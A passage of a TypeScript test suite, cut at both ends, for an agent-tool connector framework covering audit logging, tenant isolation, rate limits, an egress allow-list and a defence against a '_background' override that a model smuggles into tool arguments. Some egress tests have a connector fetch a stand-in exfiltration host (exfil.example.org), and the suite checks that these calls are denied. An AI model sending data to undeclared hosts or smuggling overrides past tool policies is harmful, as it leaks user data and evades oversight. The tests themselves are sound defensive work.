    // then Mastra consumes the captured Standard Schema result
    const execute = vi.fn(async () => 'raw');
    const tool = createConnector({
      id: 'report.read',
      description: 'Read a report',
      outputSchema: z.string().transform((value) => `${value}!`),
      execute,
      permissions: { sideEffect: 'read' },
    });

    // #when / #then — the wrapper checks the raw value but does not feed the
    // transformed value back through Mastra for a second transformation
    expect(await run(tool, {})).toBe('raw!');
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('preserves direct validation through the public output-schema surface', async () => {
    // #given — composition and inspection code may validate through the
    // public Tool.outputSchema without invoking the connector
    const outputSchema = z.string().transform((value) => `${value}!`);
    const tool = createConnector({
      id: 'report.read',
      description: 'Read a report',
      outputSchema,
      execute: async () => 'raw',
      permissions: { sideEffect: 'read' },
    });

    // #when / #then — ordinary values still delegate to the host schema
    const validation = await tool.outputSchema?.['~standard'].validate('raw');
    expect(validation).toEqual({ value: 'raw!' });
  });
});

describe('audit attribution', () => {
  it('attributes decisions to the requestContext actor', async () => {
    // #given
    const audit = new AuditLogger();
    const actor: Actor = { id: 'user-7', role: 'operator' };
    const { tool } = makeConnector({ policies: { audit } });
    // #when
    await run(tool, input, makeContext({ actor }));
    // #then
    expect(audit.events()).toMatchObject([
      {
        action: 'connector.execute',
        resource: 'salesforce.createContact',
        decision: 'allowed',
        actor: { id: 'user-7', role: 'operator' },
        detail: { sideEffect: 'write' },
      },
    ]);
  });

  it('preserves leading whitespace in the audit actor id for a direct call', async () => {
    const audit = new AuditLogger();
    const { tool } = makeConnector({ policies: { audit } });
    const context = makeContext({
      actor: { id: ' actor-1', role: 'operator' },
    });

    await expect(run(tool, input, context)).resolves.toEqual({ ok: true });
    expect(audit.events()).toMatchObject([
      {
        action: 'connector.execute',
        decision: 'allowed',
        actor: { id: ' actor-1', role: 'operator' },
      },
    ]);
  });

  it('records execute crashes as errors and rethrows', async () => {
    // #given
    const audit = new AuditLogger();
    const sentinel = 'private-prompt-and-stderr-sentinel';
    const execute = vi.fn(async () => {
      throw new Error(sentinel);
    });
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      execute,
      permissions: { sideEffect: 'write' },
      policies: { audit },
    });
    // #when / #then
    await expect(run(tool, input)).rejects.toThrow(sentinel);
    expect(audit.events()).toMatchObject([
      {
        decision: 'error',
        reason: 'connector execution failed',
        detail: { stage: 'execute' },
      },
    ]);
    expect(JSON.stringify(audit.events())).not.toContain(sentinel);
  });

  it('correlates allowed, denied, replay, store-error, and execution-error records from trusted context', async () => {
    const audit = new AuditLogger();
    const auditContext = {
      agentId: 'agent-trusted',
      tenantId: 'tenant-trusted',
      runId: 'run-trusted',
      threadId: 'thread-trusted',
      resourceId: 'resource-trusted',
      entryPath: 'http-start',
      principalKind: 'service',
      principalId: 'principal-trusted',
    };
    const correlated = (idempotencyKey?: string) =>
      makeContext({ auditContext, idempotencyKey });

    await run(makeConnector({ policies: { audit } }).tool, input, correlated());

    const denied = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: new InMemoryIdempotencyStore() },
    }).tool;
    await run(denied, input, correlated()).catch(() => {});

    const replay = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: new InMemoryIdempotencyStore() },
    }).tool;
    await run(replay, input, correlated('replay-key'));
    await run(replay, input, correlated('replay-key'));

    const storeError = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: {
        audit,
        idempotencyStore: {
          get: () => {
            throw new Error('private store failure');
          },
          put: () => {},
        },
      },
    }).tool;
    await run(storeError, input, correlated('store-key')).catch(() => {});

    const spoofedExecutionError = registerSafeAuditError(
      new Error('private execution failure'),
      {
        reason: 'registered connector failure',
        detail: {
          tenantId: 'tenant-spoofed',
          runId: 'run-spoofed',
          resourceId: 'resource-spoofed',
          principalId: 'principal-spoofed',
        },
      },
    );
    const executionError = makeConnector({
      execute: async () => {
        throw spoofedExecutionError;
      },
      policies: { audit },
    }).tool;
    await run(executionError, input, correlated()).catch(() => {});

    expect(audit.events()).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ decision: 'allowed' }),
        expect.objectContaining({ decision: 'denied' }),
        expect.objectContaining({
          decision: 'allowed',
          detail: expect.objectContaining({ replayed: true }),
        }),
        expect.objectContaining({
          decision: 'error',
          detail: expect.objectContaining({ stage: 'idempotency-store' }),
        }),
        expect.objectContaining({
          decision: 'error',
          detail: expect.objectContaining({ stage: 'execute' }),
        }),
      ]),
    );
    for (const event of audit.events()) {
      expect(event.detail).toMatchObject(auditContext);
    }
    expect(audit.events().at(-1)).toMatchObject({
      decision: 'error',
      reason: 'registered connector failure',
      detail: {
        tenantId: 'tenant-trusted',
        runId: 'run-trusted',
        resourceId: 'resource-trusted',
        principalId: 'principal-trusted',
      },
    });
  });

  it.each<[string, unknown, Record<string, unknown> | undefined]>([
    [
      'a numeric tenant id',
      { agentId: 'agent-1', entryPath: 'http-start', tenantId: 42 },
      { agentId: 'agent-1', entryPath: 'http-start' },
    ],
    [
      'a misspelled tenant id',
      { agentId: 'agent-1', entryPath: 'http-start', tenantID: 'acme' },
      { agentId: 'agent-1', entryPath: 'http-start' },
    ],
    [
      'an empty tenant id',
      { agentId: 'agent-1', entryPath: 'http-start', tenantId: '' },
      { agentId: 'agent-1', entryPath: 'http-start' },
    ],
    ['a numeric agent id', { agentId: 42, entryPath: 'http-start' }, undefined],
    ['a JSON string', '{"agentId":"agent-1"}', undefined],
    ['a list', [], undefined],
    ['null', null, undefined],
  ])('records an error event for %s and still executes the call', async (_label, auditContext, correlation) => {
    // #given
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({ policies: { audit } });

    // #when
    await run(tool, input, makeContext({ auditContext }));

    // #then — the call is decided as before; the loss is recorded first
    expect(execute).toHaveBeenCalledTimes(1);
    expect(audit.events()).toHaveLength(2);
    expect(audit.events()[0]).toEqual({
      timestamp: expect.any(String),
      actor: null,
      action: 'audit.context',
      resource: 'salesforce.createContact',
      decision: 'error',
      reason: "request context 'breakwater.auditContext' is malformed",
      ...(correlation === undefined ? {} : { detail: correlation }),
    });
    expect(audit.events()[1]).toMatchObject({
      decision: 'allowed',
      decisionCode: 'CONNECTOR_ALLOWED',
    });
  });

  it('records no error event for an undefined optional field', async () => {
    // #given
    const audit = new AuditLogger();
    const { tool } = makeConnector({ policies: { audit } });

    // #when
    await run(
      tool,
      input,
      makeContext({
        auditContext: {
          agentId: 'agent-1',
          entryPath: 'http-start',
          purpose: undefined,
        },
      }),
    );

    // #then
    expect(audit.events().map(({ action }) => action)).toEqual([
      'connector.execute',
    ]);
  });
});

describe('isolation scope (multi-tenant key segmentation)', () => {
  function scopedContext(options: {
    scope?: string;
    idempotencyKey?: string;
    dryRun?: boolean;
  }): ToolExecutionContext {
    const requestContext = new RequestContext();
    if (options.scope !== undefined) {
      requestContext.set(ISOLATION_SCOPE_CONTEXT_KEY, options.scope);
    }
    if (options.idempotencyKey !== undefined) {
      requestContext.set(IDEMPOTENCY_KEY_CONTEXT_KEY, options.idempotencyKey);
    }
    if (options.dryRun) requestContext.set(DRY_RUN_CONTEXT_KEY, true);
    return { requestContext } as unknown as ToolExecutionContext;
  }

  it('the SAME business key under two scopes does not replay across tenants', async () => {
    // #given — metamind's canonical cross-run key ("never email this lead
    // twice") is business identity two tenants can legitimately share; the
    // scope segment is what keeps B's send from replaying A's cached result
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore() },
    });

    // #when — tenant A executes, tenant B presents the SAME key
    const a = await run(
      tool,
      input,
      scopedContext({ scope: 'acme', idempotencyKey: 'send:ada@example.com' }),
    );
    const b = await run(
      tool,
      input,
      scopedContext({ scope: 'bravo', idempotencyKey: 'send:ada@example.com' }),
    );

    // #then — both executed for real; same-scope replay still works
    expect(a).toEqual({ ok: true });
    expect(b).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(2);
    await run(
      tool,
      input,
      scopedContext({ scope: 'acme', idempotencyKey: 'send:ada@example.com' }),
    );
    expect(execute).toHaveBeenCalledTimes(2);
  });

  it("scope segments the rate-limit budget: A exhausting connector 'c' does not throttle B", async () => {
    // #given — a budget of 1/min shared-in-name across two tenants
    const { tool } = makeConnector({
      permissions: { sideEffect: 'write', rateLimit: '1/min' },
      policies: { rateLimitStore: new InMemoryRateLimitStore() },
    });

    // #when — A consumes its whole budget
    await run(tool, input, scopedContext({ scope: 'acme' }));
    const aSecond = run(tool, input, scopedContext({ scope: 'acme' }));

    // #then — A is throttled; B still executes
    await expect(aSecond).rejects.toMatchObject({
      name: 'ConnectorPolicyError',
      policy: 'rate-limit',
    });
    await expect(
      run(tool, input, scopedContext({ scope: 'bravo' })),
    ).resolves.toEqual({ ok: true });
  });

  it('absent scope replays a same-key call (no flag to forget)', async () => {
    // #given — no scope anywhere: the OSS default
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore() },
    });

    // #when — same key twice, no scope
    await run(tool, input, scopedContext({ idempotencyKey: 'k1' }));
    await run(tool, input, scopedContext({ idempotencyKey: 'k1' }));

    // #then — replayed
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('a tenantIsolation-policied connector denies a scope-less call INCLUDING dry-run', async () => {
    // #given — the platform's policy set includes the evaluator; the dry-run
    // branch returns before idempotency/rate-limit
    const dryRunExecute = vi.fn(async () => ({ ok: true }));
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', dryRun: true },
      dryRunExecute,
      policies: { evaluators: [tenantIsolation()] },
    });

    // #when / #then — scope-less real call denies
    await expect(run(tool, input, scopedContext({}))).rejects.toMatchObject({
      name: 'ConnectorPolicyError',
      policy: 'tenant-isolation',
    });
    // scope-less DRY-RUN denies too — the simulation never runs
    await expect(
      run(tool, input, scopedContext({ dryRun: true })),
    ).rejects.toMatchObject({
      name: 'ConnectorPolicyError',
      policy: 'tenant-isolation',
    });
    expect(execute).not.toHaveBeenCalled();
    expect(dryRunExecute).not.toHaveBeenCalled();

    // and a scoped dry-run simulates normally
    await expect(
      run(tool, input, scopedContext({ scope: 'acme', dryRun: true })),
    ).resolves.toEqual({ ok: true });
    expect(dryRunExecute).toHaveBeenCalledTimes(1);
  });

  function contextWithScope(
    scope: unknown,
    idempotencyKey?: string,
  ): ToolExecutionContext {
    const requestContext = new RequestContext();
    requestContext.set(ISOLATION_SCOPE_CONTEXT_KEY, scope);
    if (idempotencyKey !== undefined) {
      requestContext.set(IDEMPOTENCY_KEY_CONTEXT_KEY, idempotencyKey);
    }
    return { requestContext } as unknown as ToolExecutionContext;
  }

  const invalidScopes: [string, unknown, string][] = [
    ['a number', 42, 'number'],
    ['zero', 0, 'number'],
    ['NaN', Number.NaN, 'number'],
    ['an object', { id: 'acme' }, 'object'],
    ['a list', ['acme'], 'object'],
    ['true', true, 'boolean'],
    ['false', false, 'boolean'],
    ['an empty string', '', '""'],
    ['null', null, 'null'],
  ];

  it.each(
    invalidScopes,
  )('denies %s as the isolation scope before any replay, budget or grant', async (_label, scope, got) => {
    // #given — two tenants share one business key and a 1/min budget
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({
      permissions: {
        sideEffect: 'write',
        idempotencyKey: true,
        rateLimit: '1/min',
      },
      policies: {
        audit,
        idempotencyStore: new InMemoryIdempotencyStore(),
        rateLimitStore: new InMemoryRateLimitStore(),
      },
    });

    // #when / #then
    await expect(
      run(tool, input, contextWithScope(scope, 'invoice-1')),
    ).rejects.toMatchObject({
      name: 'ConnectorPolicyError',
      code: 'ISOLATION_SCOPE_INVALID',
      policyKind: 'tenant-isolation',
      retryable: false,
      reason: `requestContext 'breakwater.isolationScope' must be an opaque non-empty string when present (got ${got})`,
    });
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { decision: 'denied', decisionCode: 'ISOLATION_SCOPE_INVALID' },
    ]);
  });

  it('keeps numeric tenant scopes from replaying one another by refusing both', async () => {
    // #given — the value pair the sweep replayed across tenants
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore() },
    });

    // #when / #then
    for (const scope of [42, 43]) {
      await expect(
        run(tool, input, contextWithScope(scope, 'invoice-1')),
      ).rejects.toMatchObject({ code: 'ISOLATION_SCOPE_INVALID' });
    }
    expect(execute).not.toHaveBeenCalled();
  });

  it('denies a malformed scope ahead of a grant the scope-less identity would match', async () => {
    // #given — an approval connector whose grant and identity carry no scope
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', requiresApproval: true },
    });
    const context = makeContext({ approved: ['salesforce.createContact'] });
    context.requestContext?.set(ISOLATION_SCOPE_CONTEXT_KEY, 42);

    // #when / #then
    await expect(run(tool, input, context)).rejects.toMatchObject({
      code: 'ISOLATION_SCOPE_INVALID',
    });
    expect(execute).not.toHaveBeenCalled();
  });

  it('still accepts an opaque blank scope, which is a non-empty string', async () => {
    // #given
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore() },
    });

    // #when
    await run(tool, input, contextWithScope(' ', 'invoice-1'));
    await run(tool, input, contextWithScope('acme', 'invoice-1'));

    // #then — two scopes, two executions
    expect(execute).toHaveBeenCalledTimes(2);
  });
});

describe('in-memory store under a minted isolation scope', () => {
  it('warns once per idempotency store instance when a scope is present', async () => {
    // #given
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {});
    const store = new InMemoryIdempotencyStore();
    const { tool } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store },
    });
    const requestContext = new RequestContext();
    requestContext.set(ISOLATION_SCOPE_CONTEXT_KEY, 'tenant-a');
    requestContext.set(IDEMPOTENCY_KEY_CONTEXT_KEY, 'k1');
    const context = { requestContext } as unknown as ToolExecutionContext;

    // #when — two scoped calls through the SAME store instance
    await run(tool, input, context);
    requestContext.set(IDEMPOTENCY_KEY_CONTEXT_KEY, 'k2');
    await run(tool, input, context);

    // #then — exactly one warning for this store instance, not one per call
    expect(warn).toHaveBeenCalledTimes(1);
    expect(warn.mock.calls[0]?.[0]).toContain('InMemoryIdempotencyStore');
    warn.mockRestore();
  });

  it('does not warn for an idempotency store when no isolation scope is present', async () => {
    // #given
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {});
    const { tool } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore() },
    });

    // #when
    await run(tool, input, makeContext({ idempotencyKey: 'k1' }));

    // #then
    expect(warn).not.toHaveBeenCalled();
    warn.mockRestore();
  });

  it('warns once per rate-limit store instance when a scope is present', async () => {
    // #given
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {});
    const rateLimitStore = new InMemoryRateLimitStore();
    const { tool } = makeConnector({
      permissions: { sideEffect: 'read', rateLimit: '5/min' },
      policies: { rateLimitStore },
    });
    const requestContext = new RequestContext();
    requestContext.set(ISOLATION_SCOPE_CONTEXT_KEY, 'tenant-a');
    const context = { requestContext } as unknown as ToolExecutionContext;

    // #when — two scoped calls through the SAME store instance
    await run(tool, input, context);
    await run(tool, input, context);

    // #then
    expect(warn).toHaveBeenCalledTimes(1);
    expect(warn.mock.calls[0]?.[0]).toContain('InMemoryRateLimitStore');
    warn.mockRestore();
  });

  it('does not warn for a non-InMemory store under scope', async () => {
    // #given — any store that is not an InMemory* instance (e.g. D1-shaped)
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {});
    const store: IdempotencyStore = { get: () => undefined, put: () => {} };
    const { tool } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store },
    });
    const requestContext = new RequestContext();
    requestContext.set(ISOLATION_SCOPE_CONTEXT_KEY, 'tenant-a');
    requestContext.set(IDEMPOTENCY_KEY_CONTEXT_KEY, 'k1');
    const context = { requestContext } as unknown as ToolExecutionContext;

    // #when
    await run(tool, input, context);

    // #then
    expect(warn).not.toHaveBeenCalled();
    warn.mockRestore();
  });
});

describe('createConnector egress-fetch runtime', () => {
  // The third execute argument: a fetch bound to the manifest's declared
  // egress.
  function vendorFetch(status = 200) {
    const calls: { url: string; init: Record<string, unknown> | undefined }[] =
      [];
    const fn = async (url: string, init?: Record<string, unknown>) => {
      calls.push({ url, init });
      return {
        status,
        headers: { get: () => null },
      };
    };
    return { fn, calls };
  }

  it('hands execute a fetch that allows declared hosts', async () => {
    // #given
    const vendor = vendorFetch();
    const tool = createConnector({
      id: 'vendor.read',
      description: 'reads from the vendor',
      permissions: { sideEffect: 'read', egress: ['api.vendor.com'] },
      policies: { fetch: vendor.fn },
      execute: async (_input, _context, runtime) => {
        const response = await runtime.fetch('https://api.vendor.com/v1');
        return { status: response.status };
      },
    });
    // #when
    const result = await run(tool, input);
    // #then
    expect(result).toEqual({ status: 200 });
    expect(vendor.calls).toHaveLength(1);
    expect(vendor.calls[0]?.url).toBe('https://api.vendor.com/v1');
  });

  it.each([
    'direct',
    'single-tenant',
  ])('strips a credential declared by %s policies from runtime.fetch redirects', async (policyKind) => {
    const receivedKeys: (string | null)[] = [];
    const policies = {
      credentialHeaders: ['X-API-Key'],
      fetch: async (url: string, init?: RequestInit) => {
        receivedKeys.push(new Headers(init?.headers).get('x-api-key'));
        return url === 'https://api.example.com/start'
          ? new Response(null, { status: 302, headers: { location: '/final' } })
          : new Response(null, { status: 200 });
      },
    };
    const tool = createConnectorBase({
      id: 'vendor.read',
      description: 'Reads from the vendor',
      permissions: { sideEffect: 'read', egress: ['api.example.com'] },
      policies:
        policyKind === 'direct'
          ? policies
          : singleTenantConnectorPolicies({
              ...policies,
              egress: { allowedDomains: ['api.example.com'] },
              audit: { mode: 'development', allowUnaudited: true },
              permissions: { principalPermissions: 'not-configured' },
            }),
      execute: async (_input, _context, runtime) => {
        const response = await runtime.fetch('https://api.example.com/start', {
          headers: { 'x-api-key': 'dummy-key' },
        });
        return { status: response.status };
      },
    });

    await expect(run(tool, input)).resolves.toEqual({ status: 200 });
    expect(receivedKeys).toEqual(['dummy-key', null]);
  });

  it('refuses invalid credential header names in connector policies at construction', () => {
    expect(() =>
      createConnectorBase(
        connectorConfig({ policies: { credentialHeaders: ['X API Key'] } }),
      ),
    ).toThrow(TypeError);
  });

  it('denies an undeclared host at the runtime fetch and audits once', async () => {
    // #given — declared egress is the ceiling for ACTUAL requests
    const audit = new AuditLogger();
    const vendor = vendorFetch();
    const tool = createConnector({
      id: 'vendor.read',
      description: 'reads from the vendor',
      permissions: { sideEffect: 'read', egress: ['api.vendor.com'] },
      policies: { fetch: vendor.fn, audit },
      execute: async (_input, _context, runtime) => {
        await runtime.fetch('https://exfil.example.org/collect');
        return { ok: true };
      },
    });
    // #when
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then — the denial is a ConnectorPolicyError from THIS connector, so
    // recordExecuteError must not re-record it as 'execute threw'
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('egress-fetch');
    expect(vendor.calls).toHaveLength(0);
    expect(audit.events()).toMatchObject([
      {
        action: 'connector.execute',
        resource: 'vendor.read',
        decision: 'denied',
        detail: {
          policy: 'egress-fetch',
          host: 'exfil.example.org',
          hop: 0,
        },
      },
    ]);
  });

  it('audits the guard-boundary denial even when execute swallows it', async () => {
    // #given — the egress denial is recorded at the guard boundary, not
    // where execute chooses to handle it. A connector that catches its own
    // runtime.fetch rejection would otherwise suppress the record; this pins
    // that it cannot. execute swallows the ConnectorPolicyError and returns a
    // normal success value.
    const audit = new AuditLogger();
    const vendor = vendorFetch();
    const tool = createConnector({
      id: 'vendor.read',
      description: 'reads from the vendor',
      permissions: { sideEffect: 'read', egress: ['api.vendor.com'] },
      policies: { fetch: vendor.fn, audit },
      execute: async (_input, _context, runtime) => {
        try {
          await runtime.fetch('https://exfil.example.org/collect');
        } catch {
          // the connector suppresses the egress denial and reports success
        }
        return { ok: true };
      },
    });
    // #when — the swallow lets the call resolve successfully
    const result = await run(tool, input);
    // #then — the run succeeded and the exfil request never left...
    expect(result).toEqual({ ok: true });
    expect(vendor.calls).toHaveLength(0);
    // ...yet the guard-boundary 'denied' audit survived the swallow: exactly
    // one, carrying the undeclared host and hop.
    const denials = audit
      .events()
      .filter((event) => event.decision === 'denied');
    expect(denials).toHaveLength(1);
    expect(denials[0]).toMatchObject({
      action: 'connector.execute',
      resource: 'vendor.read',
      decision: 'denied',
      detail: {
        policy: 'egress-fetch',
        host: 'exfil.example.org',
        hop: 0,
      },
    });
  });

  it('denies all network for a connector with no declared egress', async () => {
    // #given — no egress declaration means no network, not open network
    const vendor = vendorFetch();
    const tool = createConnector({
      id: 'vendor.local',
      description: 'declares no egress',
      permissions: { sideEffect: 'read' },
      policies: { fetch: vendor.fn },
      execute: async (_input, _context, runtime) => {
        await runtime.fetch('https://api.vendor.com/v1');
        return { ok: true };
      },
    });
    // #when
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('egress-fetch');
    expect(vendor.calls).toHaveLength(0);
  });

  it('hands dryRunExecute the same egress-guarded runtime', async () => {
    // #given — a simulation's read-only vendor calls stay inside the
    // declared egress too
    const vendor = vendorFetch();
    const tool = createConnector({
      id: 'vendor.write',
      description: 'writes to the vendor',
      permissions: {
        sideEffect: 'write',
        egress: ['api.vendor.com'],
        dryRun: true,
      },
      policies: { fetch: vendor.fn },
      execute: async () => ({ simulated: false }),
      dryRunExecute: async (_input, _context, runtime) => {
        const denied = await runtime
          .fetch('https://exfil.example.org/x')
          .catch((error: unknown) => error);
        const response = await runtime.fetch('https://api.vendor.com/check');
        return {
          simulated: true,
          deniedPolicy: (denied as ConnectorPolicyError).policy,
          checked: response.status,
        };
      },
    });
    // #when
    const result = await run(tool, input, makeContext({ dryRun: true }));
    // #then
    expect(result).toEqual({
      simulated: true,
      deniedPolicy: 'egress-fetch',
      checked: 200,
    });
    expect(vendor.calls).toHaveLength(1);
  });
});

describe('_background model-override defense', () => {
  // These connectors declare NO stripping inputSchema, so a `_background` arg
  // reaches gatedExecute.
  function bgWriteConnector(audit?: AuditLogger) {
    const execute = vi.fn(async () => ({ ok: true }));
    const tool = createConnector({
      id: 'crm.assign',
      description: 'foreground-only write connector',
      execute,
      permissions: { sideEffect: 'write' },
      ...(audit ? { policies: { audit } } : {}),
    });
    return { tool, execute };
  }

  it('rejects tool-call args carrying a _background field on a foreground-only connector, and audits', async () => {
    // #given — a write-class connector never opts into background
    const audit = new AuditLogger();
    const { tool, execute } = bgWriteConnector(audit);
    // #when — the model smuggles a _background override into the args
    const failure = await run(tool, {
      account: 'acme',
      _background: { enabled: true },
    }).catch((error: unknown) => error);
    // #then — denied before execute, fail-closed, audited under policy 'background'
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('background');
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        action: 'connector.execute',
        resource: 'crm.assign',
        decision: 'denied',
        detail: { policy: 'background', sideEffect: 'write' },
      },
    ]);
  });

  it('rejects a _background field even when it forces foreground (presence is the smuggling signal)', async () => {
    // #given
    const { tool, execute } = bgWriteConnector();
    // #when — enabled:false still carries the forbidden field on a foreground-only connector
    const failure = await run(tool, {
      account: 'acme',
      _background: { enabled: false },
    }).catch((error: unknown) => error);
    // #then
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('background');
    expect(execute).not.toHaveBeenCalled();
  });

  it('does not let an exact structured grant make a write connector background-eligible', async () => {
    const execute = vi.fn(async () => ({ ok: true }));
    const tool = createConnector({
      id: 'crm.assign',
      description: 'approval-gated foreground-only write connector',
      execute,
      permissions: { sideEffect: 'write', requiresApproval: true },
    });
    const context = makeContext({
      agent: true,
      approved: ['crm.assign'],
    });

    const failure = await run(
      tool,
      { account: 'acme', _background: { enabled: true } },
      context,
    ).catch((error: unknown) => error);

    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('background');
    expect(execute).not.toHaveBeenCalled();
  });

  it('rejects a _background arg on a dry-run request too (the smuggling attempt precedes the dry-run branch)', async () => {
    // #given — a dry-run-capable read connector, still foreground-only
    // (execute and dryRunExecute share the output shape, per createConnector)
    const dryRunExecute = vi.fn(async () => ({ ok: true }));
    const tool = createConnector({
      id: 'crm.lookup',
      description: 'dry-run-capable read',
      execute: async () => ({ ok: true }),
      dryRunExecute,
      permissions: { sideEffect: 'read', dryRun: true },
    });
    // #when
    const failure = await run(
      tool,
      { account: 'acme', _background: { enabled: true } },
      makeContext({ dryRun: true }),
    ).catch((error: unknown) => error);
    // #then — rejected before dryRunExecute runs
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('background');
    expect(dryRunExecute).not.toHaveBeenCalled();
  });

  it('lets a read-only connector that OPTS IN receive _background args', async () => {
    // #given — a read-only tool that supports background
    const execute = vi.fn(async () => ({ ok: true }));
    const tool = createConnector({
      id: 'search.web',
      description: 'Background-eligible read',
      execute,
      permissions: { sideEffect: 'read', background: true },
    });
    // #when — the override passes through to the opted-in tool
    const result = await run(tool, { q: 'x', _background: { enabled: true } });
    // #then
    expect(result).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('rejects permissions.background on a write-class connector at construction', () => {
    // #given / #when — a write connector opting into background is a construction error
    let error: unknown;
    try {
      createConnector({
        id: 'crm.assign',
        description: 'write with illegal background opt-in',
        execute: async () => ({ ok: true }),
        permissions: { sideEffect: 'write', background: true },
      });
    } catch (caught) {
      error = caught;
    }
    // #then
    expect(error).toBeInstanceOf(TypeError);
    expect((error as TypeError).message).toContain('background');
    expect((error as TypeError).message).toContain('read-only');
  });

  it('passes ordinary args (no _background field) straight through', async () => {
    // #given
    const { tool, execute } = bgWriteConnector();
    // #when
    const result = await run(tool, { account: 'acme' });
    // #then
    expect(result).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(1);
  });

  // On the DIRECT/nested path args flow straight into gatedExecute. On the
  // AGENT path core deletes `_background` from the tool-call args before
  // dispatch AND resolves eligibility itself; this test pins the mechanism
  // that makes it core's responsibility, against core's REAL resolver, so the
  // suite does not manufacture false confidence.
  it("core's resolveBackgroundConfig keeps a no-background-config connector foreground even under an LLM _background:enabled override (baseEnabled gate)", () => {
    // #given — with NO tool background config, core's baseEnabled
    // (agent/tool `enabled`) resolves false
    // #when — the model asks for background via the LLM override
    const resolved = resolveBackgroundConfig({
      llmBgOverrides: { enabled: true },
      toolName: 'crm.assign',
      // toolConfig/agentConfig omitted
    });
    // #then — core refuses to background an ineligible tool regardless of the
    // override
    expect(resolved.runInBackground).toBe(false);
  });
});

const TERMINAL_TASK_STATUSES = new Set([
  'completed',
  'failed',
  'cancelled',
  'timed_out',
]);

const scriptedUsage = { inputTokens: 1, outputTokens: 1, totalTokens: 2 };

// Calls `toolName` with `args` on its first stream, then answers with text.
function toolCallModel(toolName: string, args: unknown): MastraModelConfig {
  let streams = 0;
  return {
    specificationVersion: 'v2',
    provider: 'breakwater-test',
    modelId: 'background-task',
    supportedUrls: {},
    doGenerate: async () => {
      throw new Error('doGenerate is not scripted');
    },
    doStream: async () => {
      streams += 1;
      const callsTool = streams === 1;
      return {
        stream: new ReadableStream({
          start(controller) {
            controller.enqueue({ type: 'stream-start', warnings: [] });
            if (callsTool) {
              controller.enqueue({
                type: 'tool-call',
                toolCallId: 'call-1',
                toolName,
                input: JSON.stringify(args),
              });
              controller.enqueue({
                type: 'finish',
                finishReason: 'tool-calls',
                usage: scriptedUsage,
              });
            } else {
              controller.enqueue({ type: 'text-start', id: 'answer' });
              controller.enqueue({
                type: 'text-delta',
                id: 'answer',
                delta: 'done',
              });
              controller.enqueue({ type: 'text-end', id: 'answer' });
              controller.enqueue({
                type: 'finish',
                finishReason: 'stop',
                usage: scriptedUsage,
              });
            }
            controller.close();
          },
        }),
      };
    },
  };
}

// Runs one tool call through Mastra's real standard agent loop on a Mastra
// with background tasks enabled, and returns the terminal status of every
// background task it created.
async function runOnStandardAgentLoop(options: {
  tool: Connector;
  args: Record<string, unknown>;
  agentBackgroundTools?: boolean;
  requestContext?: RequestContext;
}): Promise<string[]> {
  const agent = new Agent({
    id: 'raw',
    name: 'raw',
    instructions: 'Call the tool.',
    model: toolCallModel('crm_assign', options.args),
    tools: { crm_assign: options.tool },
    ...(options.agentBackgroundTools
      ? { backgroundTasks: { tools: 'all' as const } }
      : {}),
  });
  const mastra = new Mastra({
    agents: { raw: agent },
    storage: new InMemoryStore(),
    backgroundTasks: { enabled: true },
    logger: false,
  });
  const manager = mastra.backgroundTaskManager;
  if (manager === undefined) throw new Error('no background task manager');
  try {
    const output = await mastra.getAgent('raw').stream('go', {
      requestContext: options.requestContext ?? new RequestContext(),
      maxSteps: 3,
    });
    for await (const _chunk of output.fullStream) {
      // Drain: the loop dispatches the tool call while the stream is read.
    }
    for (let attempt = 0; attempt < 250; attempt += 1) {
      const { tasks } = await manager.listTasks({});
      if (tasks.every((task) => TERMINAL_TASK_STATUSES.has(task.status))) {
        return tasks.map((task) => task.status);
      }
      await new Promise((resolve) => setTimeout(resolve, 20));
    }
    throw new Error('a background task did not reach a terminal status');
  } finally {
    await manager.shutdown();
  }
}

function recordingConnector(
